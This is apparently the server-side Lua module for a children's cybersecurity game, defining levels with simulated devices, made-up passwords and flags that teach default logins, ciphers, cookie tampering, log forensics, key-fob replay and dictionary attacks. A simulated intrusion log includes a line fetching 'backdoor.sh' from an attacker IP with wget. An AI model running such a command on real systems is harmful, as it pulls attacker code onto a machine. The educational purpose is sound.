-- Levels: missions, devices, passwords and flags. SERVER ONLY: it lives in ServerScriptService,
-- so players' clients can never read it. Every password and code here is made up for the game.
local C = require(script.Parent:WaitForChild("Cipher"))

local L = {}

L.missions = {
	{ id = "L1", name = "Level 1: Password House", topic = "Breaking logins", xp = 150, where = "North-west side of the ring",
		brief = "Kevin uses one password for everything. Get into his house, then into his router, and bring back the flag.",
		flag = "FLAG{default_passwords_are_dangerous}" },
	{ id = "L2", name = "Level 2: Cipher Cottage", topic = "Codebreaking", xp = 200, where = "North-east side of the ring",
		brief = "Grandma hides everything in codes. Crack the door code, then decode her four messages.",
		flag = "FLAG{never_roll_your_own_crypto}" },
	{ id = "L4", name = "Level 4: The Web Lab", topic = "Websites and cookies", xp = 250, where = "East side of the ring",
		brief = "A smart home's web dashboard has a hidden admin panel. Read the page source, follow the clues, and get in.",
		flag = "FLAG{never_trust_a_cookie}" },
	{ id = "L5", name = "Level 5: The Detective Den", topic = "Logs and forensics", xp = 300, where = "South-west side of the ring",
		brief = "Someone broke into a server last night. Dig through the login log and name the attacker's IP address.",
		flag = "FLAG{203_0_113_66}" },
	{ id = "L6", name = "Level 6: The Key Fob", topic = "Radio replay attacks", xp = 200, where = "Race track pits: up the road, then west past the mansion",
		brief = "A supercar sits locked in the race track pits. Its key fob talks to it by radio. Listen in, then make the car think you're the owner.",
		flag = "FLAG{replay_attack_unlocked}" },
	{ id = "BOSS", name = "Level 3: The Mansion", topic = "Everything so far", xp = 500, where = "North, across the street",
		brief = "Find a way into the cave under the mansion, beat the laser corridor and open the vault.",
		flag = "FLAG{i_am_the_night}" },
	{ id = "TOWER", name = "FINAL BOSS: The Tower", topic = "Phishing, hashes, traps, bombs", xp = 1000, where = "West side of the ring",
		brief = "Five floors of puzzles and death traps. Clear Levels 1, 2, 4 and 5 to get in. Each floor gives you one piece of the master password.",
		flag = "FLAG{you_beat_the_tower}" },
}

L.hosts = {
	hq = {
		title = "CYBER HQ", hq = true,
		banner = "Welcome, agent. Type 'missions' to see your jobs, 'submit FLAG{...}' to hand one in, or 'help'.",
		hint = "Flags look like FLAG{something}. Find them inside the levels and submit them here.",
	},

	-- Level 1
	["pw-door"] = {
		title = "SMARTLOCK 3000",
		banner = "Front door, Smith residence. Login required: login <user> <password>",
		users = { kevin = "Fluffy2009" },
		onSuccess = "open:PasswordHouse", successText = "The front door slides open.",
		trap = "pw-lockout",
		hint = "Who lives here? Check the mailbox. What would they use as a password? The yard has clues.",
	},
	["pw-laptop"] = {
		title = "kevin@laptop", ip = "192.168.1.20",
		banner = "Kevin's laptop. He left it logged in. Try 'ls'.",
		files = {
			["notes.txt"] = "TODO\n- change the router password from the default!!\n- router is on the network somewhere ('scan')\n- buy dog food",
			["shopping.txt"] = "milk\nbread\ndog treats\nnew password ideas?? (no)",
		},
		network = { "router" },
		hint = "Read the files. Then 'scan' the network and 'connect router'.",
	},
	router = {
		title = "ROUTER R7", ip = "192.168.1.1",
		banner = "Router admin panel. Login required: login <user> <password>",
		users = { admin = "admin" },
		protectedFiles = {
			["flag.txt"] = "FLAG{default_passwords_are_dangerous}\nSubmit it at Cyber HQ.",
			["config.txt"] = "wifi_name: SmithFamily\nwifi_password: Fluffy2009   <- same password again...\nremote_admin: ON",
		},
		trap = "pw-router",
		hint = "Devices often ship with a default login printed on a sticker. Can you see the router through the glass?",
	},

	-- Level 2
	["cipher-door"] = {
		title = "COMBINATION LOCK",
		banner = "A heavy lock. Enter the code: unlock <code>",
		code = "4242",
		onSuccess = "open:CipherCottage", successText = "The cottage door creaks open.",
		trap = "cage",
		hint = "The chalkboard text is base64 (letters, numbers, and often = at the end). Try: decode b64 <text>",
	},
	["cipher-pc"] = {
		title = "grandma-pc",
		banner = "Grandma's old PC. Try 'ls'.",
		files = {
			["readme.txt"] = "Four secret messages, each hidden a different way.\nTools: decode b64 <text> | decode rot13 <text> | decode hex <text> | caesar <shift> <text>\nJoin the four words with underscores: FLAG{word1_word2_word3_word4}",
			["msg1.txt"] = C.rot13("word one is never"),
			["msg2.txt"] = C.hexenc("word two is roll"),
			["msg3.txt"] = C.caesar("word three is your", 3),
			["msg4.txt"] = C.b64enc("word four is own_crypto"),
		},
		hint = "One message per tool. For the Caesar one, Grandma's favourite number is on the wall, and you need to shift BACK.",
	},

	-- Level 4: the Web Lab
	["web-kiosk"] = {
		title = "SMARTHOME.LOCAL",
		banner = "This house's web dashboard. You are browsing as a guest. Try: curl /",
		pages = {
			["/"] = "<html>\n  <h1>SmartHome Dashboard</h1>\n  <p>Welcome, guest! Lights: ON  Heating: 21C</p>\n  <!-- dev note: hid the admin page from search engines, see robots.txt -->\n</html>",
			["/robots.txt"] = "User-agent: *\nDisallow: /admin-panel",
			["/admin-panel"] = {
				cookie = { "role", "admin" },
				denied = "403 Forbidden\nYou are: guest\n(your browser sent the cookie role=guest)",
				body = "ADMIN PANEL\nWelcome back, admin.\nFLAG{never_trust_a_cookie}\n\nThe server believed the cookie you sent. Real sites keep who-you-are on the server.",
			},
		},
		hint = "Read the page source (curl /), follow the dev note, then look at how the site decides who you are.",
	},

	-- Level 5: the Detective Den
	["detective-pc"] = {
		title = "INCIDENT RESPONSE",
		banner = "Someone broke into this server last night. Find out who. Try: ls",
		files = {
			["readme.txt"] = "An attacker guessed passwords until one worked.\nFind the IP address that FAILED again and again and then got IN.\nTool: grep <word> <file>\nThe flag is the IP with underscores, e.g. FLAG{10_0_0_1}",
			["auth.log"] = (function()
				local lines = {}
				local function add(t, msg) table.insert(lines, "Nov 29 " .. t .. " sshd: " .. msg) end
				add("21:02:11", "Accepted password for kevin from 192.168.1.20")
				for i = 1, 6 do add(string.format("22:%02d:%02d", 10 + i, i * 7 % 60), "Failed password for root from 198.51.100.23") end
				add("22:31:40", "Accepted password for kevin from 192.168.1.20")
				for i = 1, 12 do add(string.format("23:%02d:%02d", 20 + i, i * 13 % 60), "Failed password for admin from 203.0.113.66") end
				add("23:33:05", "Accepted password for admin from 203.0.113.66")
				add("23:34:12", "admin ran: wget http://203.0.113.66/backdoor.sh")
				add("23:59:59", "Failed password for guest from 192.0.2.14")
				return table.concat(lines, "\n")
			end)(),
		},
		hint = "grep Accepted auth.log shows who got in. grep Failed auth.log shows who was guessing. Which IP is in both?",
	},

	-- Level 6: the key fob
	["car-fob"] = {
		title = "SNIFFER 433",
		banner = "A software radio someone left next to the supercar. It can listen to key fobs. Try: sniff",
		sniff = "Listening on 433.92 MHz... captured 4 packets from the owner's key fob:\n\n  [09:14:02]  LOCK     a3f1 9c2e\n  [13:47:55]  UNLOCK   7be0 41d5\n  [13:52:31]  LOCK     a3f1 9c2e\n  [17:20:08]  UNLOCK   7be0 41d5\n\nSend a code yourself with: replay <code>",
		code = "7be041d5",
		onSuccess = "carkey:Supercar",
		successText = "*beep beep* The supercar's lights flash and the doors unlock!\nFLAG{replay_attack_unlocked}\n\nThis fob sends the SAME code every time, so a recording works forever. Real cars use rolling codes: every press sends a new code, so a replayed one is rejected.\nThe car is yours now: press E on it to drive.",
		trap = "car-alarm",
		hint = "Run 'sniff'. Notice anything about the codes? Which one did the owner send to UNLOCK? Send it again with 'replay'.",
	},

	-- the self-driving taxi
	taxi = {
		title = "CYBERCAB AUTOPILOT",
		banner = "Welcome aboard! Type 'stops' to see where I go, then 'ride <stop>'. Jump to get out.",
		taxi = true,
		files = {
			["readme.txt"] = "CyberCab autopilot v2.1\nstops         list the stops\nride <stop>   drive there\nService technicians: settings are in service.cfg",
			["service.cfg"] = "# CyberCab service settings\n# TODO: take the tech login out of this file before the cabs go live!\ntech_user = tech\ntech_pin  = 4417\nturbo     = off   (techs only: 'turbo on')",
		},
		users = { tech = "4417" },
		successText = "Service mode unlocked. Try 'turbo on'.",
		trap = "taxi-eject",
		hint = "Read the files. Technicians sometimes leave their login in a config file...",
	},

	-- FINAL BOSS: the tower
	["tower-gate"] = {
		title = "TOWER GATE",
		banner = "Badge reader. Only agents who cleared Levels 1, 2, 4 and 5 may enter. Type 'access'.",
		requires = { "L1", "L2", "L4", "L5" },
		onSuccess = "open:Tower", successText = "The gate grinds open. Good luck.",
		hint = "Finish Levels 1, 2, 4 and 5 and hand in their flags at HQ, then come back.",
	},
	["tower-f1"] = {
		title = "LOBBY MAIL",
		banner = "The lobby's mail terminal. The lift code is in this week's email from the Tower admin. Type 'ls'.",
		files = {
			["email1.txt"] = "From: IT Support <support@tower-helpdesk.net>\nSubject: URGENT!!! account deleted in 10 minutes\n\nVerify NOW with the lift code 1337 and reply with your password!!!",
			["email2.txt"] = "From: Tower Admin <admin@thetower.local>\nSubject: Weekly lift code\n\nHi all, the lift code this week is 7714. Don't share it outside the building.\n- Admin",
			["email3.txt"] = "From: Tower Admin <admin@thetovver.local>\nSubject: NEW lift code, use it right now\n\nThe code changed! Use 9001 immediately.",
		},
		code = "7714", trapCodes = { "1337", "9001" }, trapCodeTrap = "gas",
		onSuccess = "lift:2", successText = "Lift unlocked.\nMASTER PASSWORD, piece 1 of 4: Never",
		trap = "gas",
		hint = "Only one email really came from the admin. Read the sender's address letter by letter.",
	},
	["tower-f2"] = {
		title = "HASH HALL",
		banner = "The admin's password is stored as a hash. Type 'ls'.",
		files = {
			["readme.txt"] = "Passwords are never stored as plain text, only as hashes.\nA hash is one-way: you can't reverse it, but you CAN hash guesses and compare.\nUse: hash <word>",
			["shadow.txt"] = "admin:" .. C.hash("dragon"),
			["wordlist.txt"] = "sunshine\nprincess\nfootball\nletmein\nmonkey\ndragon\nshadow\nmaster\nqwerty\niloveyou\npassword1\n123456",
		},
		users = { admin = "dragon" },
		onSuccess = "lift:3", successText = "Lift unlocked.\nMASTER PASSWORD, piece 2 of 4: Trust",
		trap = "laser",
		hint = "Hash each word in wordlist.txt until one matches the hash in shadow.txt. That's a dictionary attack.",
	},
	["tower-f3"] = {
		title = "LAVA CONTROL",
		banner = "You made it across. Type 'ls'.",
		files = { ["rules.txt"] = "The lift code is the number of stepping stones in the lava." },
		code = "5",
		onSuccess = "lift:4", successText = "Lift unlocked.\nMASTER PASSWORD, piece 3 of 4: The",
		trap = "lava",
		hint = "Count every stone, even the ones that keep disappearing.",
	},
	["tower-f4"] = {
		title = "BOMB CONTROL",
		banner = "A bomb is wired to the lift. Reading the defuse sheet starts the timer. Type 'ls'.",
		files = {
			["bomb.txt"] = "SERIAL: CT-4X7    WIRES: red, blue, green, yellow\n\nFollow the FIRST rule that applies:\n1. If the serial number ends in a letter, cut blue.\n2. If there is a yellow wire and the serial ends in an even number, cut yellow.\n3. If there are exactly four wires, cut the wire that is the same colour as the beacon on top of this tower.\n4. Otherwise cut red.\n\nType: cut <colour>",
		},
		bomb = { wire = "green" },
		onSuccess = "lift:5", successText = "The lift to the roof opens.\nMASTER PASSWORD, piece 4 of 4: Client",
		hint = "Work through the rules in order. You saw the beacon on your way in.",
	},
	["tower-roof"] = {
		title = "TOWER ROOT",
		banner = "Root console. Log in as root with the master password (four pieces, joined, capitals kept).",
		users = { root = "NeverTrustTheClient" },
		onSuccess = "win:Tower", successText = "ROOT ACCESS GRANTED.\nFLAG{you_beat_the_tower}\nHand it in at Cyber HQ.",
		trap = "lightning",
		hint = "Never + Trust + The + Client. It's also the golden rule of game security: never trust the client.",
	},
}

return L
